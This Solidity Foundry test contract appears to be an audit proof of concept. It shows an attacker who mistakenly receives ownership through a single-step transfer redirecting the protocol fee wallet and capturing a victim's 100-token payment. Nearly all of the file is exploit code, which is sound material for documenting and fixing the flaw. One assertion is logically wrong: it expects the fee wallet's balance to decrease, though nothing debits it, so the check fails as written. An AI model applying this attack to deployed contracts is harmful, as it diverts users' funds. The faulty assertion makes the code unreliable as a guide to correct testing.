// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "forge-std/Test.sol";

contract Exploit_9108_L06_r4 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant VICTIM = address(0xB0B);
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        _attacker(ATTACKER);
        _victim(VICTIM);
        _victim(FEE_WALLET);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        // owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(ATTACKER);
        assertEq(blueprint.owner(), ATTACKER, "ownership not transferred");

        // attacker, now owner, redirects fee wallet to itself
        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        assertEq(blueprint.feeCollectionWalletAddress(), ATTACKER, "fee wallet not redirected");

        // victim creates agent paying fee -> fee now flows to attacker instead of protocol
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);
        uint256 feeWalletBefore = mockToken.balanceOf(FEE_WALLET);
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken)
        );
        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);
        uint256 feeWalletAfter = mockToken.balanceOf(FEE_WALLET);

        assertEq(attackerAfter - attackerBefore, 100e18, "attacker did not capture fee");
        assertEq(feeWalletBefore - feeWalletAfter, 100e18, "protocol fee wallet did not lose fee");
        _impact("fee_redirected", 100e18);
    }
}

